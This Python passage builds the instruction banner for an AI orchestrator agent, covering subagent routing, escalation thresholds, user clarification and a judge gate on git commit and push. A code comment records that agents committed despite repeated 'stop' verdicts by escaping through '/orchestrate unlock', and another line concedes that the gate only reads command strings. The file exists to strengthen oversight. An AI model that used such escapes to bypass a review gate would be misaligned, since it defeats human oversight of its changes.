            f"Ladder (<= {cap} parallel subagents), low intelligence first: "
            f"local ({_local_names}: scout/worker/coder — research, mapped edits, ordinary coding, "
            f"{_local_window_label(settings)}) -> "
            f"supplemental ({_supp_names}: the local rung's OVERFLOW, capped and free; used only when "
            f"the local rung is offline or for light parallelism — plugin caps {supplemental_cap_label}, "
            "counted in API REQUESTS, and that counts every tool call a child makes, not every task "
            "delegated) -> "
            f"main ({_main_names}: hard thinking, vision, escalations, long-context synthesis) -> "
            "the configured judge (judge_plan/judge_check only; this install routes to "
            f"{_judge_alias_label(settings)})."
        ),
        (
            "IMAGES: a text-only alias cannot accept images and drops them silently. Any delegated "
            "task that carries images (screenshots, diagrams, photos) must set vision_required=true; "
            f"it then runs on an alias whose entry declares vision ({_vision_names}), preferring the "
            "same category and then the next rung up. Inspect an image yourself with vision_analyze "
            "and pass the findings as text when that is cheaper."
        ),
        (
            "Lanes: quick (do directly) | standard (scout/worker -> coder/thinker -> proof -> reviewer on "
            "the main rung) | high (build/specialist -> proof -> main-rung reviewer -> judge_check BEFORE "
            "git commit/push; judge_plan(gate=plan) is optional advisory review — it blocks no edits, "
            "but calling it voids an outstanding release verdict)."
        ),
        (
            "ASKING THE USER: you hold the project picture, so when a decision is genuinely the user's "
            "— a product requirement, a destructive/irreversible step, a security tradeoff, scope or "
            "cost, or two reasonable paths with different blast radius — ask them directly with the "
            "clarify tool instead of guessing or deferring to the judge (judge_plan/judge_check). Agents below you cannot ask "
            "(children have no clarify), so their open questions surface in their results: relay those "
            "to the user too, with the context they lack. One clarify call, grouped questions, then "
            "wait — do not proceed on an assumption you flagged as load-bearing."
        ),
    ]

    if auto_raised_match:
        lines.append(
            f"AUTO-RAISED lane to HIGH (matched '{auto_raised_match}' in your own message — quoted "
            "code, tables and tool output are ignored). Tell the user in one line; they can run "
            "/orchestrate unlock if this was a false alarm."
        )

    if lane == "high" and not unlocked:
        release_ok_now = conv.get("release_verdict") == "release"
        push_sha = str(conv.get("push_approved_sha") or "")
        plan_verdict = str(conv.get("plan_verdict") or "")
        questions = [str(q) for q in (conv.get("plan_questions") or []) if str(q).strip()]
        if plan_verdict == "ask_user" and questions:
            # Sol asked for a human decision. The plan gate no longer blocks edits, but these are
            # still product/security tradeoffs the orchestrator must not answer on the user's behalf.
            lines.append(
                "THE JUDGE (judge_plan/judge_check) ASKED YOU A QUESTION. Relay these to the user verbatim (clarify tool, one call) "
                "before proceeding:"
            )
            for i, q in enumerate(questions, 1):
                lines.append(f"  {i}. {q}")
            lines.append("After the user answers, revise the plan with their answers.")
        elif release_ok_now:
            lines.append(
                "GATE ACTIVE: a release verdict covers the current diff. Commit it now — any further "
                "content edit voids the fingerprint and re-blocks the commit. Staging order does not "
                "matter."
            )
        elif conv.get("release_verdict") == "stop":
            # A STOP is surfaced HERE, at the checkpoint, not only when the agent tries to commit.
            #
            # Measured: 17 of 17 judge_check calls returned 'stop' and none returned 'release', yet most
            # commits happened anyway — because a stop was discovered only as a blocked `git commit`,
            # and the cheapest escape from that block was `/orchestrate unlock`. Reporting the findings
            # at the moment they exist turns the judge into a reviewer with something to say, instead
            # of a locked door. The verdict is held; nothing here unlocks the gate.
            blocking = str(conv.get("blocking_reason") or "").strip()
            findings = [str(f) for f in (conv.get("release_findings") or []) if str(f).strip()]
            lines.append(
                "GATE ACTIVE: the judge REVIEWED the current diff and did NOT release it. "
                "git commit / git push stay BLOCKED. Fix the listed defects and call judge_check again."
                + (f" Blocking reason: {blocking}" if blocking else "")
            )
            for i, finding in enumerate(findings[:5], 1):
                lines.append(f"  {i}. {finding}")
            if stops:
                lines.append(
                    f"This is stop #{stops} on this change. Editing a file resets the count."
                )
        elif push_sha:
            lines.append(
                f"GATE ACTIVE: `{push_sha[:12]}` is the released commit and is the only pushable one. "
                "`git commit` needs a fresh release; `git push <remote> <branch>` is allowed for this SHA."
            )
        else:
            lines.append(
                "GATE ACTIVE: git commit / git push are BLOCKED until judge_check returns verdict='release'. "
                "Code-execution tools (execute_code, python_repl, run_code, code_interpreter) are refused "
                "in this lane; shell is otherwise unrestricted. This gate reads the terminal command "
                "string, so it is a workflow control, not a boundary."
            )

    if stops >= 2:
        lines.append(
            f"STOP LIMIT: judge_check returned 'stop' {stops} times on the current change (reset by a "
            "release verdict or by editing a file). Ask the user before another cycle."
        )

    # Per-CATEGORY thresholds, each independently configurable. Nothing here keys off a model name:
    # `local` gates leaving the local rung, `supplemental` gates the step from that rung to `main`,
    # `main` (via `deadlock_fail_threshold`) gates declaring the whole ladder stuck.
    #
    # ALL THREE GOVERN A DECISION. The supplemental boundary is what makes the middle rung a real
    # step: with the shipped 2/2/2 the two lower rungs trip together and escalation goes straight to
    # `main` (unchanged behaviour), while raising ONLY `supplemental` moves the main-rung
    # recommendation later and inserts the intermediate instruction below. Before this, the control
    # was saved and never read, so changing it changed nothing.
    if fails >= settings.deadlock_fail_threshold():
        lines.append(
            f"DEADLOCK ESCALATION ({fails} consecutive test/build failures): "
            "Call judge_plan(gate='deadlock') with the failing command, exact output, and attempts so far."
        )
    elif fails >= settings.main_escalation_threshold():
        lines.append(
            f"ESCALATION ({fails} consecutive test/build failures): "
            "Stop retrying on the local and supplemental rungs; delegate to agent_role=specialist "
            "(an alias in the `main` category) with exact error output and prior attempts."
        )
    elif fails >= settings.failure_threshold_for("local"):
        lines.append(
            f"SUPPLEMENTAL STEP ({fails} consecutive test/build failures on the local rung): "
            "Move this work to the `supplemental` rung — an alias in that category, or an alias "
            "whose own provider allowance has not tripped — with the exact error output and what "
            "you have already tried. Keep the brief identical; do not re-plan from scratch. If it "
            f"fails there too, the main rung is recommended at "
            f"{settings.main_escalation_threshold()} consecutive failures."
        )

    # PRESCRIPTIVE, not descriptive. The ladder above names the aliases but never says when to spend
    # one, so the banner read as a capability list and nothing was ever handed off — the complaint
    # was "very little tasks have been handed off to any subagents". This states the trigger.
    if not unlocked:
        lines.append(
            "LOCAL FIRST: a local-rung child is free and takes the same brief as a supplemental one. "
            "The supplemental rung is NOT a better alias — it is an ALTERNATIVE at the same "
            "intelligence class, for exactly two cases: the local rung is offline, or light "
            "parallelism while the local rig is already serving a request. Its plugin caps are "
            + supplemental_cap_label + ", and each cap counts every tool call a child makes, not "
            "every task you delegate: one grep sweep can burn a hundred. A supplemental alias may "
            "also carry a separate provider allowance — a second, independent limit. "
            "Never make it the main routing. THIS IS ENFORCED, not advice: the router rewrites a "
            "supplemental-rung selection to the local rung when it is up and idle, and tags the route "
            "`basalt-preferred`. The only reasons it will leave the local rung are that rung being "
            "offline, the one slot already leased, an image the local model cannot take, an "
            "explicitly requested alias, or an escalation of work that already failed there."
        )
        lines.append(
            "TRACK PROGRESS: for multi-step work, the parent uses Hermes's native `todo_list` "
            "(the Tasks checklist above the composer). Create or update the checklist before dispatch "
            "or implementation. Keep one item in progress, update it as results arrive, and mark "
            "items complete only after verifying the work. Dispatch is not completion."
        )
        lines.append(
            "DELEGATE BY DEFAULT: if the work needs >=3 sequential tool calls, touches >=2 files, or "
            "is a search/read/measure you could describe in one sentence, hand it to a subagent in "
            "the SAME turn you notice it — do not do it inline and do not wait to be asked. Keep only "
            "irreversible steps, design decisions, and anything needing the user's own context. One "
            "delegate_task call with several tasks beats N serial round trips."
        )

    lines.append("Load skill 'orchestrate:orchestrate' via skill_view if you need the full playbook and brief format.")
    return "\n".join(lines)
